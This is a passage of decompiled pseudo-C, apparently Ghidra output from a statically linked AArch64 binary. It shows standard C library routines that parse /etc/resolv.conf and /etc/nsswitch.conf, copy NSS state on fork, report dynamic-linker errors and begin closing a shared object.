              cVar24 = *pcVar14;
            } while (cVar24 == ' ' || cVar24 == '\t');
            if (cVar24 != '\0' && cVar24 != '\n') {
              puVar16 = (undefined1 *)FUN_0043c200(pcVar14,10);
              if (puVar16 != (undefined1 *)0x0) {
                *puVar16 = 0;
              }
              pcVar14 = (char *)FUN_0043c580(pcVar14);
              if (pcVar14 == (char *)0x0) goto LAB_0047fa18;
              FUN_0043a32c(local_218);
              local_210 = 0;
              local_218 = pcVar14;
              if (lStack_208 != -1) {
                if (lStack_208 == 0) {
                  FUN_0047ef40(&local_210,pcVar14);
                }
                else {
                  local_210 = 1;
                  *local_200 = pcVar14;
                }
              }
              cVar3 = *pcVar14;
              bVar5 = bVar6;
              while (cVar3 != '\0') {
                if (cVar3 == ' ' || cVar3 == '\t') {
                  *pcVar14 = '\0';
                  bVar5 = cVar24 == '\0' || cVar24 == '\n';
                }
                else {
                  bVar7 = !bVar5;
                  bVar5 = bVar6;
                  if ((bVar7) && (lStack_208 != -1)) {
                    if (lStack_208 == local_210) {
                      FUN_0047ef40(&local_210,pcVar14);
                    }
                    else {
                      local_200[local_210] = pcVar14;
                      local_210 = local_210 + 1;
                    }
                  }
                }
                pcVar14 = pcVar14 + 1;
                cVar3 = *pcVar14;
              }
            }
          }
          goto LAB_0047f480;
        }
LAB_0047f658:
        iVar8 = FUN_0043c664(pcVar14,"nameserver",10);
        if ((iVar8 != 0) || (pcVar14[10] != ' ' && pcVar14[10] != '\t')) {
          iVar8 = FUN_0043c664(pcVar14,"sortlist",8);
          if (iVar8 == 0) {
            bVar2 = pcVar14[8];
            uVar21 = (ulong)bVar2;
            if (bVar2 == 0x20 || bVar2 == 9) {
              pbVar27 = (byte *)(pcVar14 + 8);
              goto LAB_0047f8cc;
            }
          }
          iVar8 = FUN_0043c664(pcVar14,"options",7);
          if ((iVar8 == 0) && (pcVar14[7] == ' ' || pcVar14[7] == '\t')) {
            FUN_0047efcc(&local_250,pcVar14 + 7);
          }
          goto LAB_0047f480;
        }
        pcVar14 = pcVar14 + 10;
        do {
          pcVar14 = pcVar14 + 1;
        } while (*pcVar14 == ' ' || *pcVar14 == '\t');
        puVar16 = (undefined1 *)FUN_0048f4a0(pcVar14,&DAT_004dd858);
        if (puVar16 != (undefined1 *)0x0) {
          *puVar16 = 0;
        }
        if ((*pcVar14 != '\0' && *pcVar14 != '\n') &&
           (iVar9 = FUN_00446acc(pcVar14,local_270), iVar8 = local_270[0], iVar9 != 0)) {
          puVar22 = (undefined8 *)FUN_00439ba0(0x10);
          if (puVar22 != (undefined8 *)0x0) {
            *(undefined4 *)puVar22 = 0x35000002;
            *(int *)((long)puVar22 + 4) = iVar8;
            goto LAB_0047f8ac;
          }
          goto LAB_0047fa18;
        }
        puVar16 = (undefined1 *)FUN_0043c200(pcVar14,0x25);
        if (puVar16 != (undefined1 *)0x0) {
          *puVar16 = 0;
        }
        if ((*pcVar14 == '\0') || (iVar8 = FUN_0047dd40(10,pcVar14,&local_260), iVar8 < 1))
        goto LAB_0047f480;
        puVar22 = (undefined8 *)FUN_00439ba0(0x1c);
        if (puVar22 == (undefined8 *)0x0) goto LAB_0047fa18;
        *(undefined4 *)(puVar22 + 3) = 0;
        *puVar22 = 0x3500000a;
        puVar22[1] = local_260;
        puVar22[2] = uStack_258;
        if (puVar16 != (undefined1 *)0x0) {
          FUN_0047ce60(&local_260,puVar16 + 1,puVar22 + 3);
        }
LAB_0047f8ac:
        puVar18 = (undefined8 *)FUN_0047f184(&local_248);
        if (puVar18 == (undefined8 *)0x0) {
          FUN_0043a32c(puVar22);
          goto LAB_0047fa18;
        }
        *puVar18 = puVar22;
        goto LAB_0047f480;
      }
LAB_0047f564:
      if ((*puVar12 >> 5 & 1) != 0) goto LAB_0047fa18;
    }
    if (local_248 == 0) {
      puVar22 = (undefined8 *)FUN_0047f184(&local_248);
      if (puVar22 != (undefined8 *)0x0) {
        uVar11 = FUN_00491680(0x7f,1);
        puVar23 = (undefined4 *)FUN_00439ba0(0x10);
        if (puVar23 != (undefined4 *)0x0) {
          *puVar23 = 0x35000002;
          puVar23[1] = uVar11;
          *puVar22 = puVar23;
          goto LAB_0047f57c;
        }
        *puVar22 = 0;
      }
      goto LAB_0047fa18;
    }
LAB_0047f57c:
    if (local_210 == 0) {
      local_69 = 0;
      iVar8 = FUN_00490040(auStack_168,0xff);
      if ((iVar8 == 0) && (lVar13 = FUN_0043c200(auStack_168,0x2e), lVar13 != 0)) {
        pcVar14 = (char *)FUN_0043c580(lVar13 + 1);
        if (pcVar14 == (char *)0x0) goto LAB_0047fa18;
        FUN_0043a32c(local_218);
        local_218 = pcVar14;
        if (lStack_208 != -1) {
          if (lStack_208 == local_210) {
            FUN_0047ef40(&local_210,pcVar14);
          }
          else {
            local_200[local_210] = pcVar14;
            local_210 = local_210 + 1;
          }
        }
      }
    }
    lVar13 = FUN_0041ede0("RES_OPTIONS");
    if (lVar13 != 0) {
      FUN_0047efcc(&local_250,lVar13);
    }
    if (((lStack_240 == -1) || (lStack_208 == -1)) || (lStack_1c0 == -1)) {
      lVar13 = tpidr_el0;
      *(undefined4 *)(lVar13 + 0x50) = 0xc;
      goto LAB_0047fa18;
    }
    if ((param_2 != 0) && (uVar21 = FUN_0048feb0(param_2,puVar12), (uVar21 & 1) == 0))
    goto LAB_0047fa18;
    local_1a8 = local_238;
    local_1a0 = local_248;
    local_198 = local_200;
    local_190 = local_210;
    local_188 = local_1b8;
    local_180 = local_1c8;
    uVar17 = FUN_004806e0(auStack_1b0);
  }
  else {
    pcVar14 = (char *)FUN_0043c580();
    if (pcVar14 != (char *)0x0) {
      FUN_0043a32c(local_218);
      local_218 = pcVar14;
      if (lStack_208 != -1) {
        if (lStack_208 == local_210) {
          FUN_0047ef40(&local_210,pcVar14);
        }
        else {
          local_200[local_210] = pcVar14;
          local_210 = local_210 + 1;
        }
      }
      bVar4 = true;
      cVar24 = *pcVar14;
      while (cVar24 != '\0') {
        while( true ) {
          if (cVar24 == '\n') {
            bVar4 = true;
            *pcVar14 = '\0';
            goto LAB_0047f440;
          }
          if (cVar24 == ' ' || cVar24 == '\t') break;
          if ((!bVar4) && (lStack_208 != -1)) {
            if (lStack_208 == local_210) {
              FUN_0047ef40(&local_210,pcVar14);
            }
            else {
              local_200[local_210] = pcVar14;
              local_210 = local_210 + 1;
            }
          }
          bVar4 = true;
          pcVar14 = pcVar14 + 1;
          cVar24 = *pcVar14;
          if (cVar24 == '\0') goto LAB_0047f438;
        }
        *pcVar14 = '\0';
        bVar4 = false;
        pcVar14 = pcVar14 + 1;
        cVar24 = *pcVar14;
      }
LAB_0047f438:
      bVar4 = true;
      goto LAB_0047f440;
    }
LAB_0047fa18:
    uVar17 = 0;
  }
  FUN_0043a32c(local_250);
  FUN_0043a32c(local_218);
  if (local_248 != 0) {
    puVar22 = local_238 + local_248;
    puVar18 = local_238;
    do {
      puVar26 = puVar18 + 1;
      FUN_0043a32c(*puVar18);
      puVar18 = puVar26;
    } while (puVar26 != puVar22);
  }
  if (local_238 != local_230) {
    FUN_0043a32c();
  }
  local_248 = _DAT_004e1610;
  lStack_240 = _UNK_004e1618;
  local_238 = local_230;
  if (local_200 != local_1f8) {
    FUN_0043a32c();
  }
  local_210 = _DAT_004e1620;
  lStack_208 = _UNK_004e1628;
  local_200 = local_1f8;
  FUN_0043a32c(local_1b8);
  local_1c8 = 0;
  lStack_1c0 = 0;
  local_1b8 = 0;
  if (puVar12 != (uint *)0x0) {
    lVar13 = tpidr_el0;
    uVar11 = *(undefined4 *)(lVar13 + 0x50);
    FUN_00429f80(puVar12);
    *(undefined4 *)(lVar13 + 0x50) = uVar11;
  }
LAB_0047fad0:
  if (local_68 - *(long *)PTR_DAT_0051fb38 == 0) {
    return uVar17;
  }
  FUN_00446880(PTR_DAT_0051fb38,0,local_68 - *(long *)PTR_DAT_0051fb38);
code_r0x0047f548:
  *puVar16 = 0;
  lVar15 = FUN_0046f000(&local_250,&local_268,puVar12);
  if (lVar15 < 1) goto LAB_0047f564;
  goto LAB_0047f498;
LAB_0047f8cc:
  pbVar20 = pbVar27;
  if (0x3b < (uint)uVar21) goto LAB_0047f900;
LAB_0047f8d4:
  uVar19 = 1L << (uVar21 & 0x3f);
  if ((uVar19 & 0x800000000000401) == 0) {
    pbVar20 = pbVar27;
    if ((uVar19 & 0x100000200) != 0) goto code_r0x0047f8ec;
    goto LAB_0047f900;
  }
  goto LAB_0047f480;
code_r0x0047f8ec:
  pbVar1 = pbVar27 + 1;
  uVar21 = (ulong)*pbVar1;
  pbVar27 = pbVar27 + 1;
  pbVar20 = pbVar27;
  if (*pbVar1 < 0x3c) goto LAB_0047f8d4;
LAB_0047f900:
  pbVar27 = pbVar20;
LAB_0047f934:
  uVar25 = (uint)uVar21;
  if (uVar25 != 0x2f && uVar25 != 0x26) {
    if (((uVar25 != 0x3b) && (uVar25 >> 7 == 0)) &&
       ((*(ushort *)(*(long *)(lVar13 + 0x30) + uVar21 * 2) >> 0xd & 1) == 0))
    goto code_r0x0047f92c;
    goto LAB_0047fb1c;
  }
  *pbVar27 = 0;
  iVar9 = FUN_00446acc(pbVar20);
  iVar8 = local_270[0];
  if (iVar9 == 0) {
    *pbVar27 = (byte)uVar21;
    goto LAB_0047f8d4;
  }
  pbVar20 = pbVar27 + 1;
  *pbVar27 = (byte)uVar21;
  bVar2 = pbVar27[1];
  uVar21 = (ulong)bVar2;
  pbVar27 = pbVar20;
  if (bVar2 != 0x3b && '\0' < (char)bVar2) {
    do {
      if ((*(ushort *)(*(long *)(lVar13 + 0x30) + uVar21 * 2) >> 0xd & 1) != 0) break;
      pbVar27 = pbVar27 + 1;
      bVar2 = *pbVar27;
      uVar21 = (ulong)bVar2;
    } while ((bVar2 != 0x3b && bVar2 != 0) && bVar2 < 0x80);
  }
  *pbVar27 = 0;
  iVar10 = FUN_00446acc(pbVar20,local_270);
  iVar9 = local_270[0];
  if (iVar10 == 0) {
    iVar9 = 0xff;
    if ((iVar8 << 0x18 < 0) && (iVar9 = 0xffff, (iVar8 << 0x18 & 0xc0000000U) != 0x80000000)) {
      iVar9 = 0xffffff;
    }
  }
LAB_0047fb70:
  if (lStack_1c0 == -1) {
LAB_0047fb3c:
    *pbVar27 = (byte)uVar21;
  }
  else {
    bVar2 = (byte)uVar21;
    if (lStack_1c0 == local_1c8) {
      uVar19 = FUN_00479ca0(&local_1c8,0,8);
      if ((uVar19 & 1) == 0) {
        FUN_0043a32c();
        local_1b8 = 0;
        lStack_1c0 = _UNK_004e1528;
        local_1c8 = _DAT_004e1520;
        *pbVar27 = bVar2;
      }
      else {
        *(int *)(local_1b8 + local_1c8 * 8) = iVar8;
        *(int *)(local_1b8 + local_1c8 * 8 + 4) = iVar9;
        *pbVar27 = bVar2;
        local_1c8 = local_1c8 + 1;
      }
    }
    else {
      *(int *)(local_1b8 + local_1c8 * 8) = iVar8;
      *(int *)(local_1b8 + local_1c8 * 8 + 4) = iVar9;
      *pbVar27 = bVar2;
      local_1c8 = local_1c8 + 1;
    }
  }
  goto LAB_0047f8cc;
code_r0x0047f92c:
  pbVar27 = pbVar27 + 1;
  bVar2 = *pbVar27;
  uVar21 = (ulong)bVar2;
  uVar25 = (uint)bVar2;
  if (bVar2 == 0) {
LAB_0047fb1c:
    *pbVar27 = 0;
    iVar8 = FUN_00446acc(pbVar20,local_270);
    uVar21 = (ulong)uVar25;
    if (iVar8 == 0) goto LAB_0047fb3c;
    iVar8 = local_270[0];
    iVar9 = 0xff;
    if ((local_270[0] << 0x18 < 0) &&
       (iVar9 = 0xffff, (local_270[0] << 0x18 & 0xc0000000U) != 0x80000000)) {
      iVar9 = 0xffffff;
    }
    goto LAB_0047fb70;
  }
  goto LAB_0047f934;
}

// ---- FUN_00480350 @ 00480350 ----

long * FUN_00480350(void)

{
  long lVar1;
  int iVar2;
  ulong uVar3;
  long lVar4;
  long *plVar5;
  undefined8 uVar6;
  long *plVar7;
  undefined1 auStack_98 [48];
  undefined8 local_68;
  undefined8 uStack_60;
  undefined8 uStack_58;
  undefined8 uStack_50;
  undefined8 local_48;
  undefined8 uStack_40;
  long local_38;
  
  local_38 = *(long *)PTR_DAT_0051fb38;
  uVar3 = FUN_0048fdb0(auStack_98,"/etc/resolv.conf");
  if (((uVar3 & 1) == 0) || (lVar4 = FUN_0047fee0(), lVar4 == 0)) {
    plVar7 = (long *)0x0;
    goto LAB_004803d0;
  }
  if ((*(long *)(lVar4 + 0x20) == 0) ||
     (uVar3 = FUN_0048fca0(auStack_98,lVar4 + 0x28), (uVar3 & 1) == 0)) {
    plVar7 = (long *)FUN_0047f2e0(0,&local_68);
    if (plVar7 != (long *)0x0) {
      plVar5 = *(long **)(lVar4 + 0x20);
      if (plVar5 != (long *)0x0) {
        if (*plVar5 == 0) {
          FUN_0047ffa0();
        }
        lVar1 = *plVar5 + -1;
        if (lVar1 == 0) {
          FUN_0043a32c();
        }
        else {
          *plVar5 = lVar1;
        }
      }
      *(long **)(lVar4 + 0x20) = plVar7;
      uVar3 = FUN_0048fca0(auStack_98,&local_68);
      if ((uVar3 & 1) == 0) {
        *(undefined8 *)(lVar4 + 0x28) = 0xffffffffffffffff;
      }
      else {
        *(undefined8 *)(lVar4 + 0x48) = local_48;
        *(undefined8 *)(lVar4 + 0x50) = uStack_40;
        *(undefined8 *)(lVar4 + 0x30) = uStack_60;
        *(undefined8 *)(lVar4 + 0x28) = local_68;
        *(undefined8 *)(lVar4 + 0x40) = uStack_50;
        *(undefined8 *)(lVar4 + 0x38) = uStack_58;
      }
      goto LAB_00480468;
    }
  }
  else {
    plVar7 = *(long **)(lVar4 + 0x20);
    if (plVar7 != (long *)0x0) {
LAB_00480468:
      if (*plVar7 == 0) {
        uVar6 = 0xa7;
LAB_0048048c:
        FUN_00460a80("conf->__refcount > 0","resolv_conf.c",uVar6,"__resolv_conf_get_current");
      }
      lVar4 = *plVar7 + 1;
      *plVar7 = lVar4;
      if (lVar4 == 0) {
        uVar6 = 0xa9;
        goto LAB_0048048c;
      }
    }
  }
  iVar2 = FUN_004b09a0(0,&DAT_00534958);
  if (1 < iVar2) {
    FUN_00431204(&DAT_00534958);
  }
LAB_004803d0:
  if (local_38 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(PTR_DAT_0051fb38,0,local_38 - *(long *)PTR_DAT_0051fb38);
  }
  return plVar7;
}

// ---- FUN_00481dc0 @ 00481dc0 ----

void FUN_00481dc0(undefined8 *param_1,undefined8 *param_2,ulong param_3)

{
  undefined8 *puVar1;
  undefined8 *puVar2;
  undefined4 uVar3;
  byte bVar4;
  ushort uVar5;
  int iVar6;
  uint uVar7;
  undefined8 uVar8;
  ulong uVar9;
  uint *puVar10;
  long lVar11;
  byte *pbVar12;
  long lVar13;
  byte *pbVar15;
  ulong uVar16;
  long local_218;
  byte *local_1e8;
  undefined8 uStack_1e0;
  undefined1 auStack_1d8 [48];
  long local_1a8;
  long local_1a0;
  undefined1 local_128 [16];
  undefined1 auStack_118 [16];
  undefined1 local_108 [16];
  undefined1 local_f8 [16];
  undefined1 local_e8 [16];
  undefined1 local_d8 [16];
  undefined1 local_c8 [16];
  undefined1 auStack_b8 [16];
  undefined1 local_a8 [16];
  undefined1 auStack_98 [16];
  undefined1 local_88 [16];
  undefined1 local_78 [16];
  long local_68;
  char *pcVar14;
  
  param_3 = param_3 & 0xffffffff;
  puVar1 = param_1 + 0x17;
  local_68 = *(long *)PTR_DAT_0051fb38;
  if ((int)*puVar1 == 0) {
    uVar9 = FUN_0048fdb0(auStack_1d8,"/etc/nsswitch.conf");
    if ((uVar9 & 1) != 0) {
      puVar2 = param_1 + 0x18;
      iVar6 = FUN_004b0730(0,1,puVar2);
      if (iVar6 != 0) {
        FUN_00431100(puVar2);
      }
      uVar9 = FUN_0048fca0(auStack_1d8,param_1);
      if ((uVar9 & 1) != 0) {
        uVar8 = param_1[param_3 + 6];
LAB_00482054:
        *param_2 = uVar8;
        iVar6 = FUN_004b09a0(0,puVar2);
        if (1 < iVar6) {
          FUN_00431204(puVar2);
        }
        goto LAB_00481e14;
      }
      iVar6 = FUN_00443b40(&DAT_004dc308,&local_1a8);
      if (param_1[param_3 + 6] == 0) {
        if (iVar6 == 0) {
          param_1[0x19] = local_1a0;
          param_1[0x1a] = local_1a8;
        }
      }
      else {
        if (iVar6 != 0) {
LAB_004820bc:
          *(undefined4 *)puVar1 = 1;
          uVar8 = param_1[param_3 + 6];
          goto LAB_00482054;
        }
        if (param_1[0x19] == 0) {
          param_1[0x19] = local_1a0;
          param_1[0x1a] = local_1a8;
        }
        else {
          if ((param_1[0x19] != local_1a0) || (local_1a8 != param_1[0x1a])) goto LAB_004820bc;
          param_1[0x19] = local_1a0;
          param_1[0x1a] = param_1[0x1a];
        }
      }
      iVar6 = FUN_004b09a0(0,puVar2);
      if (1 < iVar6) {
        FUN_00431204(puVar2);
      }
      local_128._0_12_ = ZEXT812(0);
      local_128._12_4_ = 0;
      auStack_118 = local_128;
      local_108 = local_128;
      local_f8 = local_128;
      local_e8 = local_128;
      local_d8 = local_128;
      local_c8 = local_128;
      auStack_b8 = local_128;
      local_a8 = local_128;
      auStack_98 = local_128;
      local_88 = local_128;
      local_78 = local_128;
      puVar10 = (uint *)FUN_0042a620("/etc/nsswitch.conf",&DAT_004dad78);
      if (puVar10 == (uint *)0x0) {
        lVar11 = tpidr_el0;
        if ((*(uint *)(lVar11 + 0x50) < 0x29) &&
           ((0x10000302006U >> ((ulong)*(uint *)(lVar11 + 0x50) & 0x3f) & 1) != 0)) {
LAB_00482104:
          if (local_78._0_8_ == 0) {
            local_78._0_8_ = local_a8._0_8_;
          }
          if (local_88._8_8_ == 0) {
            local_88._8_8_ = auStack_b8._8_8_;
          }
          if (local_d8._0_8_ == 0) {
            local_d8._0_8_ = local_e8._0_8_;
          }
          lVar11 = 0;
          do {
            if (*(long *)(local_f8 + lVar11 * 8) == 0) {
              bVar4 = (&DAT_004e7070)[lVar11];
              if (bVar4 == 4) {
                pcVar14 = "nis";
              }
              else if (bVar4 < 5) {
                pcVar14 = "files dns";
                if (bVar4 != 2) {
                  pcVar14 = "files";
                }
              }
              else {
                if (bVar4 != 5) goto LAB_00482138;
                pcVar14 = "nis nisplus";
              }
              lVar13 = FUN_00491880(pcVar14);
              *(long *)(local_f8 + lVar11 * 8) = lVar13;
              if (lVar13 == 0) {
                lVar11 = tpidr_el0;
                if (*(int *)(lVar11 + 0x50) != 0xc) {
                  FUN_00460a80("errno == ENOMEM","nss_database.c",0x9f,"nss_database_select_default"
                              );
                }
                if (puVar10 == (uint *)0x0) goto LAB_004822ec;
                FUN_00429f80(puVar10);
                uVar8 = 0;
                *(undefined4 *)(lVar11 + 0x50) = 0xc;
                goto LAB_00481e18;
              }
            }
LAB_00482138:
            lVar11 = lVar11 + 1;
          } while (lVar11 != 0x11);
          uVar7 = FUN_0048feb0(local_128,puVar10);
          if (puVar10 != (uint *)0x0) {
            lVar11 = tpidr_el0;
            uVar3 = *(undefined4 *)(lVar11 + 0x50);
            FUN_00429f80(puVar10);
            *(undefined4 *)(lVar11 + 0x50) = uVar3;
          }
          if ((uVar7 & 1) == 0) {
LAB_004822ec:
            uVar8 = 0;
            goto LAB_00481e18;
          }
          uVar9 = FUN_0048fca0(local_128,auStack_1d8);
          if ((uVar9 & 1) == 0) {
            local_128._0_8_ = 0xffffffffffffffff;
          }
          iVar6 = FUN_004b0730(0,1,puVar2);
          if (iVar6 != 0) {
            FUN_00431100(puVar2);
          }
          if ((int)*puVar1 == 0) {
            param_1[1] = local_128._8_8_;
            *param_1 = local_128._0_8_;
            param_1[3] = auStack_118._8_8_;
            param_1[2] = auStack_118._0_8_;
            param_1[5] = local_108._8_8_;
            param_1[4] = local_108._0_8_;
            param_1[7] = local_f8._8_8_;
            param_1[6] = local_f8._0_8_;
            param_1[8] = local_e8._0_8_;
            param_1[9] = local_e8._8_8_;
            param_1[0xb] = local_d8._8_8_;
            param_1[10] = local_d8._0_8_;
            param_1[0xd] = local_c8._8_8_;
            param_1[0xc] = local_c8._0_8_;
            param_1[0xf] = auStack_b8._8_8_;
            param_1[0xe] = auStack_b8._0_8_;
            param_1[0x11] = local_a8._8_8_;
            param_1[0x10] = local_a8._0_8_;
            param_1[0x13] = auStack_98._8_8_;
            param_1[0x12] = auStack_98._0_8_;
            param_1[0x14] = local_88._0_8_;
            param_1[0x15] = local_88._8_8_;
            param_1[0x17] = local_78._8_8_;
            param_1[0x16] = local_78._0_8_;
          }
          *param_2 = param_1[param_3 + 6];
          iVar6 = FUN_004b09a0(0,puVar2);
          if (1 < iVar6) {
            FUN_00431204(puVar2);
          }
          goto LAB_00481e14;
        }
      }
      else {
        local_218 = tpidr_el0;
        *puVar10 = *puVar10 | 0x8000;
        local_1e8 = (byte *)0x0;
        uStack_1e0 = 0;
LAB_00481f50:
        lVar11 = FUN_0046f000(&local_1e8,&uStack_1e0,puVar10);
        if ((*puVar10 >> 5 & 1) == 0) {
          if ((*puVar10 >> 4 & 1) != 0) {
            FUN_0043a32c(local_1e8);
            goto LAB_00482104;
          }
          if (lVar11 < 1) {
            FUN_00460a80("ret > 0","nss_database.c",0x11c,"nss_database_reload_1");
          }
          lVar11 = *(long *)(local_218 + 0x30);
          uVar9 = (ulong)*local_1e8;
          uVar5 = *(ushort *)(lVar11 + uVar9 * 2);
          pbVar12 = local_1e8;
          while ((uVar5 >> 0xd & 1) != 0) {
            pbVar12 = pbVar12 + 1;
            uVar9 = (ulong)*pbVar12;
            uVar5 = *(ushort *)(lVar11 + uVar9 * 2);
          }
          pbVar15 = pbVar12;
          uVar16 = uVar9;
          if ((int)uVar9 != 0) {
            while (((*(ushort *)(lVar11 + uVar16 * 2) >> 0xd & 1) == 0 && ((int)uVar9 != 0x3a))) {
              pbVar15 = pbVar15 + 1;
              bVar4 = *pbVar15;
              uVar9 = (ulong)bVar4;
              if (bVar4 == 0) goto LAB_00481f50;
              uVar16 = (ulong)(uint)bVar4;
            }
            if (pbVar15 != pbVar12) {
              bVar4 = *pbVar15;
              pbVar12 = pbVar15;
              if (bVar4 != 0) {
                while (pbVar15 = pbVar12,
                      bVar4 == 0x3a || (*(ushort *)(lVar11 + (ulong)bVar4 * 2) & 0x2000) != 0) {
                  pbVar15 = pbVar12 + 1;
                  *pbVar12 = 0;
                  bVar4 = *pbVar15;
                  if (bVar4 == 0) break;
                  lVar11 = *(long *)(local_218 + 0x30);
                  pbVar12 = pbVar15;
                }
              }
              iVar6 = FUN_00481ca0();
              if (-1 < iVar6) {
                lVar11 = FUN_00491880(pbVar15);
                if (lVar11 == 0) goto LAB_00482080;
                *(long *)(local_f8 + (long)iVar6 * 8) = lVar11;
              }
            }
          }
          goto LAB_00481f50;
        }
        local_218 = tpidr_el0;
LAB_00482080:
        FUN_0043a32c(local_1e8);
        uVar3 = *(undefined4 *)(local_218 + 0x50);
        FUN_00429f80(puVar10);
        *(undefined4 *)(local_218 + 0x50) = uVar3;
      }
    }
    uVar8 = 0;
  }
  else {
    *param_2 = param_1[param_3 + 6];
LAB_00481e14:
    uVar8 = 1;
  }
LAB_00481e18:
  if (local_68 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(uVar8,PTR_DAT_0051fb38,0,local_68 - *(long *)PTR_DAT_0051fb38);
  }
  return;
}

// ---- FUN_00482708 @ 00482708 ----

void FUN_00482708(byte *param_1)

{
  undefined8 *puVar1;
  undefined8 uVar2;
  undefined8 uVar3;
  undefined8 uVar4;
  undefined8 uVar5;
  undefined8 uVar6;
  undefined8 uVar7;
  undefined8 uVar8;
  undefined8 uVar9;
  undefined8 uVar10;
  undefined8 uVar11;
  undefined8 uVar12;
  
  puVar1 = DAT_00534968;
  if ((*param_1 & 1) == 0) {
    if (DAT_00534968 != (undefined8 *)0x0) {
      DAT_00534968 = (undefined8 *)0x0;
    }
    return;
  }
  if (DAT_00534968 != (undefined8 *)0x0) {
    uVar4 = *(undefined8 *)(param_1 + 8);
    uVar3 = *(undefined8 *)(param_1 + 0x20);
    uVar2 = *(undefined8 *)(param_1 + 0x18);
    uVar8 = *(undefined8 *)(param_1 + 0x30);
    uVar7 = *(undefined8 *)(param_1 + 0x28);
    uVar6 = *(undefined8 *)(param_1 + 0x40);
    uVar5 = *(undefined8 *)(param_1 + 0x38);
    uVar11 = *(undefined8 *)(param_1 + 0x48);
    uVar12 = *(undefined8 *)(param_1 + 0x50);
    uVar10 = *(undefined8 *)(param_1 + 0x60);
    uVar9 = *(undefined8 *)(param_1 + 0x58);
    DAT_00534968[1] = *(undefined8 *)(param_1 + 0x10);
    *puVar1 = uVar4;
    puVar1[3] = uVar3;
    puVar1[2] = uVar2;
    puVar1[5] = uVar8;
    puVar1[4] = uVar7;
    puVar1[7] = uVar6;
    puVar1[6] = uVar5;
    puVar1[8] = uVar11;
    puVar1[9] = uVar12;
    puVar1[0xb] = uVar10;
    puVar1[10] = uVar9;
    uVar4 = *(undefined8 *)(param_1 + 0x68);
    uVar3 = *(undefined8 *)(param_1 + 0x80);
    uVar2 = *(undefined8 *)(param_1 + 0x78);
    uVar8 = *(undefined8 *)(param_1 + 0x90);
    uVar7 = *(undefined8 *)(param_1 + 0x88);
    uVar6 = *(undefined8 *)(param_1 + 0xa0);
    uVar5 = *(undefined8 *)(param_1 + 0x98);
    uVar11 = *(undefined8 *)(param_1 + 0xa8);
    uVar12 = *(undefined8 *)(param_1 + 0xb0);
    uVar10 = *(undefined8 *)(param_1 + 0xc0);
    uVar9 = *(undefined8 *)(param_1 + 0xb8);
    puVar1[0xd] = *(undefined8 *)(param_1 + 0x70);
    puVar1[0xc] = uVar4;
    puVar1[0xf] = uVar3;
    puVar1[0xe] = uVar2;
    puVar1[0x11] = uVar8;
    puVar1[0x10] = uVar7;
    puVar1[0x13] = uVar6;
    puVar1[0x12] = uVar5;
    puVar1[0x14] = uVar11;
    puVar1[0x15] = uVar12;
    puVar1[0x17] = uVar10;
    puVar1[0x16] = uVar9;
    *(undefined4 *)(puVar1 + 0x18) = 0;
    return;
  }
  FUN_00460a80("local != NULL","nss_database.c",0x20b,"__nss_database_fork_subprocess");
}

// ---- FUN_00482c20 @ 00482c20 ----

void FUN_00482c20(undefined4 param_1,char *param_2,undefined8 param_3,char *param_4)

{
  char *pcVar1;
  long lVar2;
  char *extraout_x1;
  undefined8 *puVar3;
  
  lVar2 = tpidr_el0;
  pcVar1 = "DYNAMIC LINKER BUG!!!";
  if (param_4 != (char *)0x0) {
    pcVar1 = param_4;
  }
  puVar3 = *(undefined8 **)(lVar2 + -0x28);
  if (puVar3 != (undefined8 *)0x0) {
    FUN_00482e20(*puVar3,param_2,pcVar1);
    *(undefined4 *)puVar3[1] = param_1;
    FUN_0048a1c0(puVar3 + 2,1);
    param_2 = extraout_x1;
  }
  if (param_2 == (char *)0x0) {
    param_2 = "";
  }
  FUN_00482b20(param_1,param_2);
}

// ---- FUN_004927a0 @ 004927a0 ----

undefined1 * FUN_004927a0(undefined1 *param_1,uint param_2)

{
  bool bVar1;
  uint *puVar2;
  long *plVar3;
  long *plVar4;
  undefined4 *puVar5;
  uint uVar6;
  char cVar7;
  ushort uVar8;
  undefined1 *puVar9;
  bool bVar10;
  undefined *puVar11;
  undefined *puVar12;
  undefined *puVar13;
  undefined1 *puVar14;
  int iVar16;
  uint uVar17;
  uint uVar18;
  long lVar19;
  long *plVar20;
  long lVar21;
  undefined8 uVar22;
  undefined4 *puVar23;
  ulong uVar24;
  ulong uVar25;
  long lVar26;
  uint *puVar27;
  long lVar28;
  long *plVar29;
  ulong uVar30;
  long lVar31;
  int iVar32;
  long lVar33;
  long *plVar34;
  long lVar35;
  ulong uVar36;
  ulong uVar37;
  long *plVar38;
  bool bVar39;
  long lVar40;
  ulong uVar41;
  uint uVar42;
  uint uVar43;
  undefined1 auStack_e0 [16];
  undefined1 *puVar15;
  
  iVar32 = *(int *)(param_1 + 0x360);
  *(int *)(param_1 + 0x360) = iVar32 + -1;
  puVar13 = PTR_PTR_0051ffe0;
  if ((iVar32 + -1 == 0) && ((*(ushort *)(param_1 + 0x364) & 3) == 2)) {
    if (DAT_00534ba0 == 0) {
      lVar40 = *(long *)(param_1 + 0x30);
      plVar4 = (long *)(PTR_PTR_0051ffe0 + lVar40 * 0x78);
      do {
        DAT_00534ba0 = 1;
        uVar6 = *(uint *)(plVar4 + 1);
        uVar37 = (ulong)uVar6;
        uVar25 = uVar37 * 8 + 0xf;
        puVar14 = auStack_e0;
        puVar9 = auStack_e0;
        puVar15 = auStack_e0;
        while (puVar15 != auStack_e0 + -(uVar25 & 0xfffff0000)) {
          puVar14 = puVar9 + -0x10000;
          *(undefined8 *)(puVar9 + -0xfc00) = 0;
          puVar15 = puVar9 + -0x10000;
          puVar9 = puVar9 + -0x10000;
        }
        uVar25 = uVar25 & 0xfff0;
        lVar31 = -uVar25;
        *(undefined8 *)(puVar14 + lVar31) = 0;
        if (0x3ff < uVar25) {
          *(undefined8 *)(puVar14 + lVar31 + 0x400) = 0;
        }
        plVar38 = (long *)(puVar14 + lVar31 + 0x10);
        lVar26 = *plVar4;
        if (lVar26 == 0) {
          if (uVar6 != 0) goto LAB_00493350;
          if (param_1 == (undefined1 *)0x0) {
            FUN_00495808(plVar38,0,0,1);
          }
          else {
            iVar32 = *(int *)(param_1 + 0x42c);
            lVar31 = *plVar38;
            plVar38[iVar32] = lVar31;
            *(int *)(lVar31 + 0x42c) = iVar32;
            *plVar38 = (long)param_1;
            *(undefined4 *)(param_1 + 0x42c) = 0;
            FUN_00495808(plVar38,0,1);
          }
        }
        else {
          lVar33 = 0;
          do {
            iVar32 = (int)lVar33;
